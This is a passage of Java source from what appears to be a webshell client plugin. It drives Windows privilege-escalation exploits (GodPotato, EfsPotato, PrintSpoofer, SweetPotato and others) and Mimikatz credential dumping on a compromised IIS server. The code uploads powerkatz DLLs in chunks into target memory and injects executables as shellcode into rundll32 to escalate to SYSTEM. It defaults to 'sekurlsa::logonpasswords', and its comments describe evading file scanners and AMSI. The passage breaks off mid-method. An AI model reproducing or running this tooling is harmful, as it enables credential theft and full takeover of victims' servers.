    /** Headless Web API entry for C# Mimikatz (in-proc reflective or spawn). */
    public String runMimikatzHeadless(String args, boolean inProc, String channel) throws Exception {
        return runMimikatzHeadless(args, inProc, channel, true, null);
    }

    /** Headless Web API entry for C# Mimikatz with explicit LSA-fallback control. */
    public String runMimikatzHeadless(String args, boolean inProc, String channel, boolean lsaFallback) throws Exception {
        return runMimikatzHeadless(args, inProc, channel, lsaFallback, null);
    }

    /** Headless Web API entry for C# Mimikatz with LSA-fallback control and real-time output callback. */
    public String runMimikatzHeadless(String args, boolean inProc, String channel, boolean lsaFallback,
                                      java.util.function.BiConsumer<Integer, String> progressSink) throws Exception {
        this.headlessProgressSink = progressSink;
        try {
            String effectiveArgs = (args == null || args.trim().isEmpty())
                    ? "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"" : args.trim();
            this.lsaFallbackCheckBox.setSelected(lsaFallback);
            if (!inProc) {
                emitHeadlessProgress(40, "[*] 正在通过起进程方式注入 Mimikatz...");
                byte[] res = runMimikatzSpawn(effectiveArgs);
                return res == null ? "[!] No response from spawn mimikatz" : decode(res);
            }
            String unsupported = inProcUnsupported();
            if (unsupported != null) return unsupported;
            String ch = normalizeInprocChannel(channel);
            StringBuilder report = new StringBuilder();
            emitHeadlessProgress(15, "[*] 正在加载 MimikatzInProc / 上传 powerkatz 与通道模块 (channel=" + ch + ")...");
            InProcPrep prep = prepareInProc(ch);
            if (prep.includeNote != null) report.append(prep.includeNote).append('\n');
            report.append("==== Preflight ====\n").append(prep.probeText).append("\n\n");
            emitHeadlessProgress(65, report.toString() + "[*] 预检完成，正在下发进程内 Mimikatz 任务...");
            runInProcJob(effectiveArgs, prep.memFile, prep.godFile, prep.efsFile, prep.rprnFile, prep.pnFile, prep.sweetFile, ch, report);
            return report.toString();
        } finally {
            this.headlessProgressSink = null;
        }
    }

    private void emitHeadlessProgress(int pct, String text) {
        java.util.function.BiConsumer<Integer, String> sink = this.headlessProgressSink;
        if (sink != null) {
            try {
                sink.accept(pct, text);
            } catch (Throwable ignored) {}
        }
    }

    private String normalizeInprocChannel(String raw) {
        if (raw == null || raw.trim().isEmpty()) return inprocChannelCode();
        String c = raw.trim().toLowerCase();
        if ("godpotato".equals(c)) return "god";
        if ("efsrpc".equals(c)) return "efs";
        return c;
    }

    // ------------------------------------------------------------------
    // Mimikatz
    // ------------------------------------------------------------------

    /** automaticBindClick 按字段名绑定: initBofButton -> initBofButtonClick */
    private void initBofButtonClick(ActionEvent actionEvent) {
        this.initBofButton.setEnabled(false);
        this.bofResultTextArea.setText("[*] state=running 初始化 BofLoader...");
        new Thread(new Runnable() {
            public void run() {
                String out;
                try {
                    out = runBofHeadless(true, null, "", null);
                } catch (Exception e) {
                    Log.error(e);
                    out = "[!] 初始化失败: " + (e.getMessage() == null ? e.toString() : e.getMessage());
                }
                final String text = out;
                SwingUtilities.invokeLater(new Runnable() {
                    public void run() {
                        bofResultTextArea.setText(text);
                        initBofButton.setEnabled(true);
                    }
                });
            }
        }, "gsl5-click").start();
    }

    /** BOF 参数语法：类型:值（空格分隔，值可加引号）。s/z=UTF8+长度，w=UTF16LE+长度，i=BE32，h=BE16，b=hex。 */
    private static byte[] packBofArgs(String text) throws Exception {
        java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream();
        int i = 0, n = text.length();
        while (i < n) {
            while (i < n && Character.isWhitespace(text.charAt(i))) i++;
            if (i >= n) break;
            StringBuilder tok = new StringBuilder();
            boolean inQuote = false;
            while (i < n) {
                char c = text.charAt(i);
                if (c == '"') { inQuote = !inQuote; i++; continue; }
                if (!inQuote && Character.isWhitespace(c)) break;
                tok.append(c); i++;
            }
            String t = tok.toString();
            if (t.isEmpty()) continue;
            String type = "s";
            String val = t;
            if (t.length() >= 2 && t.charAt(1) == ':') {
                type = t.substring(0, 1).toLowerCase(Locale.ROOT);
                val = t.substring(2);
            }
            if ("s".equals(type) || "z".equals(type)) {
                byte[] b = val.getBytes("UTF-8");
                writeBe32(out, b.length + 1);
                out.write(b);
                out.write(0);
            } else if ("w".equals(type)) {
                byte[] b = val.getBytes("UTF-16LE");
                writeBe32(out, b.length + 2);
                out.write(b);
                out.write(0);
                out.write(0);
            } else if ("i".equals(type)) {
                writeBe32(out, Integer.parseInt(val.trim()));
            } else if ("h".equals(type)) {
                int v = Integer.parseInt(val.trim());
                out.write((v >> 8) & 0xff);
                out.write(v & 0xff);
            } else if ("b".equals(type)) {
                String hex = val.replace(" ", "");
                byte[] b = new byte[hex.length() / 2];
                for (int k = 0; k < b.length; k++) {
                    b[k] = (byte) Integer.parseInt(hex.substring(k * 2, k * 2 + 2), 16);
                }
                writeBe32(out, b.length);
                out.write(b);
            } else {
                throw new IllegalArgumentException("未知 BOF 参数类型: " + type);
            }
        }
        return out.toByteArray();
    }

    private static void writeBe32(java.io.ByteArrayOutputStream out, int v) {
        out.write((v >> 24) & 0xff);
        out.write((v >> 16) & 0xff);
        out.write((v >> 8) & 0xff);
        out.write(v & 0xff);
    }

    private static String packBofArgsText(String text) throws Exception {
        if (text == null || text.trim().isEmpty()) return "";
        String t = text.trim();
        if (t.startsWith("b64:") || t.startsWith("hex:") || t.startsWith("raw:")) return t;
        byte[] packed = packBofArgs(t);
        return "b64:" + java.util.Base64.getEncoder().encodeToString(packed);
    }

    private boolean bofReady() {
        try {
            return "1".equals(shellEntity.getEnv(ENV_BOF_READY, ""));
        } catch (Throwable t) {
            return false;
        }
    }

    /** automaticBindClick 按字段名绑定: runBofButton -> runBofButtonClick */
    private void runBofButtonClick(ActionEvent actionEvent) {
        final String path = this.bofPathTextField.getText() == null ? "" : this.bofPathTextField.getText().trim();
        final String argText = this.bofArgsTextField.getText() == null ? "" : this.bofArgsTextField.getText().trim();
        this.runBofButton.setEnabled(false);
        this.bofResultTextArea.setText("[*] state=running 执行中...");
        new Thread(new Runnable() {
            public void run() {
                String out;
                try {
                    if (path.isEmpty()) {
                        throw new IllegalStateException("请填写本地 BOF 文件");
                    }
                    byte[] bof = java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(path));
                    out = runBofHeadless(false, bof, argText, null);
                } catch (Exception e) {
                    Log.error(e);
                    out = "[!] " + (e.getMessage() == null ? e.toString() : e.getMessage());
                }
                final String text = out;
                SwingUtilities.invokeLater(new Runnable() {
                    public void run() {
                        bofResultTextArea.setText(text);
                        runBofButton.setEnabled(true);
                    }
                });
            }
        }, "gsl5-click").start();
    }

    /** automaticBindClick 按字段名绑定: reflectButton -> reflectButtonClick */
    private void reflectButtonClick(ActionEvent actionEvent) {
        final String path = this.dllPathTextField.getText() == null ? "" : this.dllPathTextField.getText().trim();
        final boolean dotnet = this.reflectModeComboBox.getSelectedItem() != null
                && String.valueOf(this.reflectModeComboBox.getSelectedItem()).startsWith(".NET");
        final String export = this.exportTextField.getText() == null ? "" : this.exportTextField.getText().trim();
        final String arg = this.dllArgTextField.getText() == null ? "" : this.dllArgTextField.getText().trim();
        this.reflectButton.setEnabled(false);
        this.reflectResultTextArea.setText("[*] state=running 加载中...");
        new Thread(new Runnable() {
            public void run() {
                String out;
                try {
                    if (path.isEmpty()) {
                        throw new IllegalStateException("请填写本地 DLL 路径");
                    }
                    byte[] dll = java.nio.file.Files.readAllBytes(java.nio.file.Paths.get(path));
                    out = runReflectDllHeadless(dll, dotnet, export, arg, null);
                } catch (Exception e) {
                    Log.error(e);
                    out = "[!] " + (e.getMessage() == null ? e.toString() : e.getMessage());
                }
                final String text = out;
                SwingUtilities.invokeLater(new Runnable() {
                    public void run() {
                        reflectResultTextArea.setText(text);
                        reflectButton.setEnabled(true);
                    }
                });
            }
        }, "gsl5-click").start();
    }

    /** automaticBindClick 按字段名绑定: mimikatzButton -> mimikatzButtonClick */
    private void mimikatzButtonClick(ActionEvent actionEvent) {
        new Thread(new Runnable() {
            public void run() {
                runMimikatz();
            }
        }, "potato_tool-mimikatz").start();
    }

    private String inprocChannelCode() {
        String v = String.valueOf(this.inprocChannelComboBox.getSelectedItem());
        if (CH_EFS.equals(v)) return "efs";
        if (CH_SPOOLER.equals(v)) return "spooler";
        if (CH_PN.equals(v)) return "printnotify";
        if (CH_SWEET.equals(v)) return "sweetpotato";
        if (CH_GOD.equals(v)) return "god";
        return "auto";
    }

    private void runMimikatz() {
        final String args = this.mimikatzCommandTextField.getText() == null
                ? "" : this.mimikatzCommandTextField.getText().trim();
        final boolean inProc = MZK_INPROC.equals(String.valueOf(this.mimikatzModeComboBox.getSelectedItem()));
        setMimikatzBusy(true);
        setStatus("Mimikatz: 执行中 (" + (inProc ? "进程内" : "起进程") + ")...", COLOR_MUTED);
        // MCP 的 plugin_invoke 靠 result 文本是否还在变化判断任务是否结束；
        // 下发/预检阶段还没有任何输出，这里先放一个 running 标记，避免被当成“已完成”。
        setMimikatzResult(inProc
                ? "[JOB] state=running elapsed=0s (准备中)"
                : "[JOB] state=running elapsed=0s (起进程注入中；宿主起不来会快速返回，目标不支持时请改用进程内反射)");
        final long start = System.currentTimeMillis();
        final StringBuilder report = new StringBuilder();
        boolean ok = true;
        try {
            if (inProc) {
                String unsupported = inProcUnsupported();
                if (unsupported != null) {
                    ok = false;
                    report.append(unsupported).append('\n');
                } else {
                    InProcPrep prep = prepareInProc();
                    if (prep.includeNote != null) {
                        report.append(prep.includeNote).append('\n');
                    }
                    report.append("==== 预检 (同一 eval 通道) ====\n").append(prep.probeText).append("\n\n");
                    setStatus("Mimikatz: 任务已下发，轮询输出...", COLOR_MUTED);
                    ok = runInProcJob(args, prep.memFile, prep.godFile, prep.efsFile, prep.rprnFile, prep.pnFile, prep.sweetFile, prep.channel, report);
                }
            } else {
                byte[] result = runMimikatzSpawn(args);
                if (result == null) {
                    ok = false;
                    report.append("[!] 服务端无响应 (evalFunc 返回 null)：请求超时或 POST 被拦截");
                } else if (result.length == 0) {
                    ok = false;
                    report.append("[!] 服务端返回 0 字节 (payload 空响应)");
                } else {
                    report.append(decode(result));
                }
            }
        } catch (final Exception e) {
            ok = false;
            Log.error(e);
            report.append("[!] ").append(e.getMessage() == null ? e.toString() : e.getMessage());
        }
        report.append("\n\n[*] 客户端耗时 ").append(System.currentTimeMillis() - start).append(" ms");
        final boolean finalOk = ok;
        final String text = report.toString();
        SwingUtilities.invokeLater(new Runnable() {
            public void run() {
                mimikatzResultTextArea.setText(text);
                mimikatzResultTextArea.setCaretPosition(text.length());
                setStatus(finalOk ? "Mimikatz 执行完成" : "Mimikatz 执行失败", finalOk ? COLOR_OK : COLOR_ERR);
            }
        });
        setMimikatzBusy(false);
    }

    private void setMimikatzResult(final String text) {
        SwingUtilities.invokeLater(new Runnable() {
            public void run() {
                mimikatzResultTextArea.setText(text);
            }
        });
    }

    private void setMimikatzBusy(final boolean busy) {
        SwingUtilities.invokeLater(new Runnable() {
            public void run() {
                mimikatzButton.setEnabled(!busy);
                runButton.setEnabled(!busy);
            }
        });
    }

    /** 进程内模式的前提：w3wp 位数必须与 lsass 一致 */
    private String inProcUnsupported() {
        if (this.payload.isX64() == PayloadArch.isOsX64(this.payload)) {
            return null;
        }
        return "[!] 当前进程位数与 lsass 不一致 (WoW64)。\n"
                + "进程内只能加载与当前进程同位的 powerkatz，32 位进程读不了 64 位 lsass。\n"
                + "请改用「" + MZK_SPAWN + "」方式，或换 64 位进程的会话。";
    }

    private static final class InProcPrep {
        final String memFile;
        final String godFile;
        final String efsFile;
        final String rprnFile;
        final String pnFile;
        final String sweetFile;
        final String channel;
        final String probeText;
        final String includeNote;

        InProcPrep(String memFile, String godFile, String efsFile, String rprnFile, String pnFile, String sweetFile, String channel, String probeText, String includeNote) {
            this.memFile = memFile;
            this.godFile = godFile;
            this.efsFile = efsFile;
            this.rprnFile = rprnFile;
            this.pnFile = pnFile;
            this.sweetFile = sweetFile;
            this.channel = channel;
            this.probeText = probeText;
            this.includeNote = includeNote;
        }
    }

    /**
     * 上载 powerkatz.dll（固定 256KB 分片，避免大报文被网关截断）和 GodPotato.dll，
     * 再做一次小请求预检：确认 eval 通道、模块加载、memfile 都正常，再去跑强制认证。
     *
     * GodPotato.dll 除了走 include，还额外上传一份原始字节（godfile）：目标端 ctx 过期、
     * include 被 AMSI 拦、或程序集加载抛异常时，模块可以用这份字节自己 Assembly.Load，
     * 并把真实异常写进任务日志——不再只显示一句“GodPotato 加载错误”。
     */
    private InProcPrep prepareInProc() throws Exception {
        return prepareInProc(inprocChannelCode());
    }

    private InProcPrep prepareInProc(String targetChannel) throws Exception {
        String ch = (targetChannel != null && !targetChannel.trim().isEmpty())
                ? targetChannel.trim() : inprocChannelCode();
        boolean needAuto = "auto".equalsIgnoreCase(ch);
        // 按需 include 通道程序集，避免仅选用单通道时额外下发全部模块
        String note = (needAuto || "god".equalsIgnoreCase(ch))
                ? includeModule("GodPotato.Run", "assets/TH_TOOLS/GodPotato.dll")
                : null;
        String mzkNote = includeModule("MimikatzInProc.Run", "assets/MimikatzInProc.dll");
        if (mzkNote != null) {
            note = (note == null ? "" : note + "\n") + mzkNote;
        }

        int once = this.shellEntity.getOnceBigFileUploadByteNum();
        int chunk = once > 0 ? Math.min(once, PayloadArch.PE_UPLOAD_CHUNK_CAP) : PayloadArch.PE_UPLOAD_CHUNK_CAP;

        emitHeadlessProgress(20, "[*] 正在上传 powerkatz.dll...");
        byte[] dll = readAsset(this.payload.isX64() ? "assets/powerkatz-64.dll" : "assets/powerkatz-32.dll");
        if (dll == null || dll.length == 0) {
            throw new IllegalStateException("powerkatz dll asset missing");
        }
        String memFile = uploadChunked(dll, chunk, "powerkatz");

        String godFile = null;
        if (needAuto || "god".equalsIgnoreCase(ch)) {
            byte[] god = readAsset("assets/TH_TOOLS/GodPotato.dll");
            if (god != null && god.length > 0) godFile = uploadChunked(god, chunk, "GodPotato");
        }
        String efsFile = null;
        if (needAuto || "efs".equalsIgnoreCase(ch)) {
            byte[] efs = readAsset("assets/SharpEfsPotato.dll");
            if (efs != null && efs.length > 0) efsFile = uploadChunked(efs, chunk, "SharpEfsPotato");
        }
        String rprnFile = null;
        if (needAuto || "spooler".equalsIgnoreCase(ch)) {
            byte[] rprn = readAsset("assets/GslnRprn.dll");
            if (rprn != null && rprn.length > 0) rprnFile = uploadChunked(rprn, chunk, "GslnRprn");
        }
        String pnFile = null;
        if (needAuto || "printnotify".equalsIgnoreCase(ch)) {
            byte[] pn = readAsset("assets/TH_TOOLS/PrintNotifyPotato.dll");
            if (pn != null && pn.length > 0) pnFile = uploadChunked(pn, chunk, "PrintNotifyPotato");
        }
        String sweetFile = null;
        if (needAuto || "sweetpotato".equalsIgnoreCase(ch)) {
            byte[] sweet = readAsset("assets/SweetPotato.dll");
            if (sweet != null && sweet.length > 0) sweetFile = uploadChunked(sweet, chunk, "SweetPotato");
        }

        emitHeadlessProgress(55, "[*] 正在预检 MimikatzInProc.Run (channel=" + ch + ")...");

        ReqParameter probeParam = new ReqParameter();
        probeParam.add("probe", "1");
        probeParam.add("memfile", memFile);
        if (godFile != null) {
            probeParam.add("godfile", godFile);
        }
        if (efsFile != null) {
            probeParam.add("efsfile", efsFile);
        }
        if (rprnFile != null) {
            probeParam.add("rprnfile", rprnFile);
        }
        if (pnFile != null) {
            probeParam.add("pnfile", pnFile);
        }
        if (sweetFile != null) {
            probeParam.add("sweetfile", sweetFile);
        }
        probeParam.add("channel", ch);
        byte[] probe = this.payload.evalFunc("MimikatzInProc.Run", "run", probeParam);
        if (probe == null || probe.length == 0) {
            throw new IllegalStateException("预检无响应：eval 通道没有返回数据，"
                    + "请确认会话存活、请求未被拦截 (mimikatz 未执行)");
        }
        String probeText = decode(probe);
        int uploaded = memfileSize(probeText);
        if (uploaded > 0 && uploaded != dll.length) {
            throw new IllegalStateException("powerkatz 分片不完整: memfile " + uploaded
                    + " / 期望 " + dll.length + " 字节，请重试 (mimikatz 未执行)");
        }
        return new InProcPrep(memFile, godFile, efsFile, rprnFile, pnFile, sweetFile, ch, probeText, note);
    }

    /** 从预检输出 "[*] dll: memfile mem://x -> 812544 bytes" 里取 memfile 长度。 */
    private static int memfileSize(String probeText) {
        if (probeText == null) {
            return -1;
        }
        java.util.regex.Matcher m = java.util.regex.Pattern
                .compile("memfile\\s+\\S+\\s*->\\s*(\\d+)\\s*bytes").matcher(probeText);
        return m.find() ? Integer.parseInt(m.group(1)) : -1;
    }

    private byte[] readAsset(String asset) throws Exception {
        InputStream in = this.getClass().getResourceAsStream(asset);
        if (in == null) {
            return null;
        }
        return functions.readInputStreamAutoClose(in);
    }

    /** 分片写进目标端 mem://，返回 memfile 名。 */
    private String uploadChunked(byte[] data, int chunk, String label) throws Exception {
        String memFile = "mem://" + UUID.randomUUID().toString();
        int totalParts = Math.max(1, (data.length + chunk - 1) / chunk);
        int partIdx = 0;
        for (int off = 0; off < data.length; off += chunk) {
            if (Thread.currentThread().isInterrupted()) {
                throw new InterruptedException("已取消上传");
            }
            partIdx++;
            emitHeadlessProgress(25, "[*] 上传 " + label + " 分片 (" + partIdx + "/" + totalParts + ", " + data.length + " bytes)...");
            byte[] part = Arrays.copyOfRange(data, off, Math.min(off + chunk, data.length));
            String lastErr = null;
            boolean ok = false;
            // 大报文经网关偶尔会丢响应（evalFunc 返回 null，表现为空串）：
            // 同一 offset 的写入是幂等的，重试即可，不必重新建 memfile。
            for (int attempt = 1; attempt <= UPLOAD_CHUNK_ATTEMPTS && !ok; attempt++) {
                String ret = null;
                try {
                    ret = this.payload.bigFileUpload(memFile, (long) off, part);
                } catch (Throwable t) {
                    lastErr = t.toString();
                }
                if ("ok".equals(ret)) {
                    ok = true;
                    break;
                }
                if (lastErr == null) {
                    lastErr = ret == null || ret.isEmpty() ? "(空响应/响应非 gzip)" : ret;
                }
                if (attempt < UPLOAD_CHUNK_ATTEMPTS) {
                    String retryMsg = "[JOB] " + label + " 分片 offset=" + off + " 第 " + attempt
                            + " 次失败: " + lastErr + "，重试中";
                    emitHeadlessProgress(28, retryMsg);
                    setMimikatzResult(retryMsg);
                    Thread.sleep(700L * attempt);
                }
            }
            if (!ok) {
                throw new IllegalStateException(label + " 分片上传失败 (offset " + off + "): " + lastErr);
            }
        }
        return memFile;
    }

    private static final int UPLOAD_CHUNK_ATTEMPTS = 4;

    // ==== 进程内任务：start 下发 + 短轮询 ====
    private static final long INPROC_POLL_MS = 900L;
    private static final long INPROC_TIMEOUT_MS = 15 * 60 * 1000L;

    private String decode(byte[] data) {
        if (data == null || data.length == 0) {
            return "";
        }
        return this.encoding == null ? new String(data) : this.encoding.Decoding(data);
    }

    /** 下发任务。目标端起后台线程后立即返回，不等 mimikatz 跑完。 */
    private String startInProc(String args, String memFile, String godFile, String efsFile, String rprnFile, String pnFile, String sweetFile, String channel) throws Exception {
        ReqParameter parameter = new ReqParameter();
        parameter.add("action", "start");
        parameter.add("command", args);
        parameter.add("memfile", memFile);
        if (godFile != null) {
            parameter.add("godfile", godFile);
        }
        if (efsFile != null) {
            parameter.add("efsfile", efsFile);
        }
        if (rprnFile != null) {
            parameter.add("rprnfile", rprnFile);
        }
        if (pnFile != null) {
            parameter.add("pnfile", pnFile);
        }
        if (sweetFile != null) {
            parameter.add("sweetfile", sweetFile);
        }
        if (channel != null) {
            parameter.add("channel", channel);
        }
        parameter.add("lsafallback", lsaFallbackCheckBox.isSelected() ? "true" : "false");
        byte[] result = this.payload.evalFunc("MimikatzInProc.Run", "run", parameter);
        if (result == null) {
            throw new IllegalStateException("start 请求无响应 (evalFunc 返回 null)：会话可能已失效");
        }
        if (result.length == 0) {
            throw new IllegalStateException("start 请求返回 0 字节 (payload 空响应)");
        }
        return decode(result);
    }

    private String pollInProc() {
        try {
            ReqParameter parameter = new ReqParameter();
            parameter.add("action", "poll");
            byte[] result = this.payload.evalFunc("MimikatzInProc.Run", "run", parameter);
            if (result == null || result.length == 0) {
                return null;
            }
            return decode(result);
        } catch (Exception e) {
            return null;
        }
    }

    /**
     * 目标端后台线程跑完整流程，客户端只做短轮询。
     *
     * 关键点：每个 HTTP 请求都在毫秒级返回。以前那种“一个请求里等 mimikatz 跑完”的写法，
     * 一旦超过 IIS 的 pingMaximumResponseTime（默认 90 秒），工作进程就会被健康检查判死
     * 并强制回收 —— 表现就是跑完 mimikatz 之后整个会话全没了。
     */
    private boolean runInProcJob(String args, String memFile, String godFile, String efsFile, String rprnFile, String pnFile, String sweetFile, String channel, StringBuilder report) throws Exception {
        final String prefix = report.toString();
        String text = startInProc(args, memFile, godFile, efsFile, rprnFile, pnFile, sweetFile, channel);
        long deadline = System.currentTimeMillis() + INPROC_TIMEOUT_MS;
        int missed = 0;
        while (true) {
            final String shown = prefix + text;
            emitHeadlessProgress(80, shown);
            SwingUtilities.invokeLater(new Runnable() {
                public void run() {
                    mimikatzResultTextArea.setText(shown);
                    mimikatzResultTextArea.setCaretPosition(shown.length());
                }
            });
            if (!text.contains("state=running")) {
                break;
            }
            if (Thread.currentThread().isInterrupted()) {
                text = text + "\n[!] 任务已被操作员取消。";
                break;
            }
            if (System.currentTimeMillis() > deadline) {
                text = text + "\n[!] 客户端等待超时 (15 分钟)。任务可能仍在目标端跑，可再点一次「执行」查看状态。";
                break;
            }
            Thread.sleep(INPROC_POLL_MS);
            String next = pollInProc();
            if (next == null) {
                missed++;
                if (missed >= 3) {
                    text = "[JOB] state=missing\n"
                            + "[!] 连续 3 次轮询都没有响应：目标 worker 很可能已经崩溃/重启，会话表随之丢失。\n"
                            + "    进程内执行把宿主带走时就会这样。请重新连接会话，下次改用「" + MZK_SPAWN + "」。";
                    break;
                }
                continue;
            }
            missed = 0;
            text = next;
        }
        report.append(text);
        return text.contains("state=done");
    }

    /** 起进程：原有 runPe2 路径（TH_TOOLS 已提权时 potato 会以 SYSTEM 起宿主进程并注入）。 */
    private byte[] runMimikatzSpawn(String args) throws Exception {
        String t = activeTypeOrEnv();
        if (isNativeType(t)) {
            // 原生土豆自己起 SYSTEM 宿主并注入，宿主取面板“启动文件”
            return runMimikatzViaNative(t, args);
        }
        byte[] pe = functions.readInputStreamAutoClose(this.getClass().getResourceAsStream(
                this.payload.isX64() ? "/shells/plugins/generic/assets/mimikatz-64.exe"
                        : "/shells/plugins/generic/assets/mimikatz-32.exe"));
        if (pe == null || pe.length == 0) {
            throw new IllegalStateException("mimikatz exe asset missing");
        }
        ShellcodeLoader loader = getFrameLoader();
        if (loader == null) {
            loader = new shells.plugins.csharp.ShellcodeLoader();
            loader.init(this.shellEntity);
        }
        // 提权注入路径下宿主进程的 stdout 接不回 HTTP，mimikatz 的 dump 会「看不见」。
        // 这里让它用自带 log 命令写临时文件再读回；非提权路径返回 null 走原来的 runPe2。
        byte[] captured = null;
        if (loader instanceof shells.plugins.csharp.ShellcodeLoader) {
            captured = ((shells.plugins.csharp.ShellcodeLoader) loader)
                    .runPe2CaptureMimikatzLog(args, pe, 6000);
        }
        return captured != null ? captured : loader.runPe2(args, pe, 15000);
    }

    private String runOne(String type, String cmd) throws Exception {
        if (EFS.equals(type)) {
            includeModule("EfsPotato.EfsPotato", "assets/EfsPotato.dll");
            ReqParameter parameter = new ReqParameter();
            parameter.add("pipe", String.valueOf(this.pipeComboBox.getSelectedItem()));
            parameter.add("exploitMethod", String.valueOf(this.methodComboBox.getSelectedItem()));
            parameter.add("cmd", shells.plugins.generic.PayloadArch.wow64NativeCmd(this.payload, cmd));
            return this.encoding.Decoding(this.payload.evalFunc("EfsPotato.EfsPotato", "run", parameter));
        }
        if (DEAD.equals(type)) {
            // DeadPotato = GodPotato 的维护分支：RPCSS-DCOM 触发，自带 CreatePipe 回显子进程输出
            includeModule("DeadPotato.Run", "assets/DeadPotato.dll");
            ReqParameter parameter = new ReqParameter();
            parameter.add("cmd", cmd);
            return this.encoding.Decoding(this.payload.evalFunc("DeadPotato.Run", "run", parameter));
        }
        if (GOD.equals(type)) {
            // GodPotato：RPCSS-DCOM 强制认证，进程内反射执行；Run.run 读 cmd + shellcode
            includeModule("GodPotato.Run", "assets/TH_TOOLS/GodPotato.dll");
            ReqParameter parameter = new ReqParameter();
            parameter.add("cmd", cmd);
            return this.encoding.Decoding(this.payload.evalFunc("GodPotato.Run", "run", parameter));
        }
        if (SIGMA.equals(type)) {
            // SigmaPotato 同样是 RPCSS-DCOM，原生支持反射调用（args[0] = 完整命令行）
            includeModule("SigmaPotatoNs.Run", "assets/SigmaPotato.dll");
            ReqParameter parameter = new ReqParameter();
            parameter.add("cmd", cmd);
            return this.encoding.Decoding(this.payload.evalFunc("SigmaPotatoNs.Run", "run", parameter));
        }
        if (SHARPEFS.equals(type)) {
            // SharpEfsPotato 用 CreateProcessWithTokenW + NewConsole，stdout 接不回，
            // 适配层把命令重定向到临时文件再读回。
            includeModule("SharpEfsPotatoNs.Run", "assets/SharpEfsPotato.dll");
            ReqParameter parameter = new ReqParameter();
            parameter.add("cmd", cmd);
            return this.encoding.Decoding(this.payload.evalFunc("SharpEfsPotatoNs.Run", "run", parameter));
        }
        if (PRINTS.equals(type)) {
            // 原生 C++ 版（mingw 源码编译）：不走落盘（目标安全软件会拦 exe 启动），
            // 由 runPe2 把 EXE 转 shellcode 注入宿主进程（面板"启动文件"，默认 rundll32）。
            return runNativePe("PrintSpoofer", "assets/PrintSpoofer.exe", cmd);
        }
        if (JUICYNG.equals(type)) {
            return runNativePe("JuicyPotatoNG", "assets/JuicyPotatoNG.exe", cmd);
        }
        if (COERCED.equals(type)) {
            return runNativePe("CoercedPotato", "assets/CoercedPotato.exe", cmd);
        }
        if (PETIT.equals(type)) {
            byte[] exe = functions.readInputStreamAutoClose(this.getClass().getResourceAsStream(
                    this.payload.isX64() ? "/shells/plugins/generic/assets/efsPotato-64.exe"
                            : "/shells/plugins/generic/assets/efsPotato-32.exe"));
            ShellcodeLoader loader = resolveLoader();
            if (loader == null) {
                throw new IllegalStateException("未找到 ShellcodeLoader");
            }
            return this.encoding.Decoding(loader.runPe2("\"" + cmd + "\"", exe, 6000));
        }
        if (LEMON.equals(type)) {
            includeModule("Screen.Run", "assets/lemon.dll");
            return this.encoding.Decoding(this.payload.evalFunc("Screen.Run", "run", new ReqParameter()));
        }
        if (BAD.equals(type)) {
            includeModule("BadPotato.Run", "assets/BadPotato.dll");
            ReqParameter parameter = new ReqParameter();
            parameter.add("cmd", cmd);
            return this.encoding.Decoding(this.payload.evalFunc("BadPotato.Run", "run", parameter));
        }
        if (SWEET.equals(type)) {
            includeModule("SweetPotato.Run", "assets/SweetPotato.dll");
            ReqParameter parameter = new ReqParameter();
            parameter.add("cmd", cmd);
            parameter.add("clsid", this.clsidTextField.getText().trim());
            return this.encoding.Decoding(this.payload.evalFunc("SweetPotato.Run", "run", parameter));
        }
        throw new IllegalArgumentException("未知方式: " + type);
    }

    /** 同一模块只 include 一次；include 失败时仍尝试 eval（可能已加载过） */
    /** @return null 表示正常；否则是给用户看的失败说明。 */
    private String includeModule(String moduleName, String asset) throws Exception {
        if (this.loadedModules.contains(moduleName)) {
            return null;
        }
        InputStream inputStream = this.getClass().getResourceAsStream(asset);
        if (inputStream == null) {
            throw new IllegalStateException("asset not found: " + asset);
        }
        byte[] data = functions.readInputStreamAutoClose(inputStream);
        boolean ok;
        try {
            ok = this.payload.include(moduleName, data);
        } catch (Exception e) {
            Log.error(e);
            ok = false;
        }
        this.loadedModules.add(moduleName);
        if (ok) {
            return null;
        }
        Log.log("[potato_tool] include " + moduleName + " failed");
        return "[!] include " + moduleName + " 没有返回 ok（会话 ctx 可能已过期 / AMSI 拦截）；"
                + "GodPotato 会改用上传的原始字节自行加载。";
    }

    private ShellcodeLoader getFrameLoader() {
        try {
            if (this.shellEntity != null && this.shellEntity.getFrame() != null) {
                Object plugin = this.shellEntity.getFrame().getPlugin("ShellcodeLoader");
                if (plugin instanceof ShellcodeLoader) {
                    return (ShellcodeLoader) plugin;
                }
            }
        } catch (Throwable t) {
            Log.error(t);
        }
        return null;
    }

    /** MCP / headless（frame==null）时 frame 里没有 ShellcodeLoader，现场建一个。 */
    private ShellcodeLoader resolveLoader() {
        ShellcodeLoader loader = getFrameLoader();
        if (loader != null) {
            return loader;
        }
        try {
            loader = new shells.plugins.csharp.ShellcodeLoader();
            loader.init(this.shellEntity);
            return loader;
        } catch (Throwable t) {
            Log.error(t);
            return null;
        }
    }

    /**
     * 原生 C++ 土豆（内存版）：EXE 由 peToShellcode 转 shellcode，注入宿主进程；
     * 宿主就是 ShellcodeLoader 上"启动文件"里填的内容（默认 rundll32.exe），
     * runPe2 会把它拼在参数前面当 command line，土豆从这个 command line 里取自己的 argv。
     * 所以这里只传土豆参数，绝不自己再塞一个宿主路径，否则土豆看到的 argv[1]
     * 就成了宿主路径、-i/-c 全部解析不到（PrintSpoofer 会报 "Please specify a command"）。
     * 目标端不落 exe 文件，绕过按文件扫描/拦截启动的安全软件。
     *
     * 回显：两个原生工具都以 SYSTEM 起子进程且不继承我们的 stdout 管道，
     * 所以用户命令统一重定向到 C:\Users\Public（AppPool 可读 SYSTEM 写的文件），
     * runPe2 返回后再轮询读回。
     */
    private String runNativePe(String label, String asset, String cmd) throws Exception {
        byte[] exe = readAsset(asset);
        if (exe == null || exe.length == 0) {
            return "[!] 内置资源缺失: " + asset;
        }
        ShellcodeLoader loader = resolveLoader();
        if (loader == null) {
            throw new IllegalStateException("未找到 ShellcodeLoader");
        }
        // runPe2 要求 commandLine 非空，且会用 excuteFileTextField.getText() + " " + commandLine；
        // 字段被清空时补回与面板默认一致的宿主，避免 command line 以 "-i" 开头导致 CreateProcess 失败。
        if (loader.excuteFileTextField != null
                && loader.excuteFileTextField.getText().trim().isEmpty()) {
            loader.excuteFileTextField.setText(this.payload.isX64()
                    ? "C:\\Windows\\System32\\rundll32.exe"
                    : "C:\\Windows\\SysWOW64\\rundll32.exe");
        }
